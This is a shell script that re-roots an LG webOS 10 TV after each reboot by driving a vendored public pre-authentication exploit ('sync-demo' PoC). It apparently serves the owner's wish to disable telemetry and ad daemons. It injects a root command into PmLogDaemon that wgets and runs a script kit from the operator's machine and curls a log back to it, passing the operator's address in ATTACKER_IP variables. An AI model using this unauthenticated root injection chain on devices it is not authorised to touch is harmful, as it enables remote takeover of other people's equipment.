#!/bin/sh
# relock.sh -- after the TV reboots, re-establish root and re-apply the kit.
#
# webOS 10 has no start-devmode.sh for Homebrew Channel to hook, and the rootfs
# is a read-only squashfs, so there is nowhere writable that the boot sequence
# executes. Persistence is therefore "re-run one command", not "install a hook".
#
#   ./relock.sh
#   TV_IP=<tv-ip> MAC_IP=<this-computer-ip> ./relock.sh
#
# Needs SSD's public sync-demo PoC at vendor/ssd/exploit.py (see vendor/README.md).
#
# Uses the pre-auth sync-demo chain (no PIN, no Dev Mode, no account), then
# applies 10-lockdown + 20-speed over that root channel.
set -u
HERE=$(CDPATH='' cd -- "$(dirname -- "$0")" && pwd)
TV_IP=${TV_IP:?set TV_IP=<tv-ip>}
MAC_IP=${MAC_IP:?set MAC_IP=<this-computer-ip>}
PORT=${PORT:-8000}
SSD="$HERE/vendor/ssd/exploit.py"

[ -f "$SSD" ] || { echo "missing $SSD -- see vendor/README.md" >&2; exit 1; }

TMP=$(mktemp -d) || exit 1
trap 'rm -rf "$TMP"; [ -n "${SRV:-}" ] && kill "$SRV" 2>/dev/null' EXIT INT TERM

tar -czf "$TMP/kit.tgz" -C "$HERE" scripts || exit 1
( cd "$TMP" && exec python3 -m http.server "$PORT" >/dev/null 2>&1 ) &
SRV=$!
sleep 1
echo "[relock] serving kit on $MAC_IP:$PORT, target $TV_IP"

# Runs as root inside PmLogDaemon. Guarded so the three shell invocations the
# injection produces only apply once.
SHELL_CMD='[ -e /tmp/.relock_done ] || { cd /tmp; wget -q -O kit.tgz http://'"$MAC_IP:$PORT"'/kit.tgz; tar xzf kit.tgz; sh /tmp/scripts/10-lockdown.sh --apply --kill-daemons --decline-consent; sh /tmp/scripts/20-speed.sh --apply; sh /tmp/scripts/30-tune.sh --apply; killall uploadd rdxd admanager remotelogger update 2>/dev/null; touch /tmp/.relock_done; } 2>/tmp/relock.log; curl -s --max-time 8 --data-binary @/tmp/relock.log http://'"$MAC_IP"':9999/relock'

echo "[relock] triggering chain"
( cd "$HERE/vendor/ssd" && TV_IP="$TV_IP" ATTACKER_IP="$MAC_IP" ATTACKER_PORT=8088 \
    SHELL_CMD="$SHELL_CMD" \
    uv run --quiet --with websockets python exploit.py ) || {
    echo "[relock] chain failed" >&2; exit 1; }

echo "[relock] done. Verify with: sh scripts/30-verify.sh over ssh, or watch the beacon."
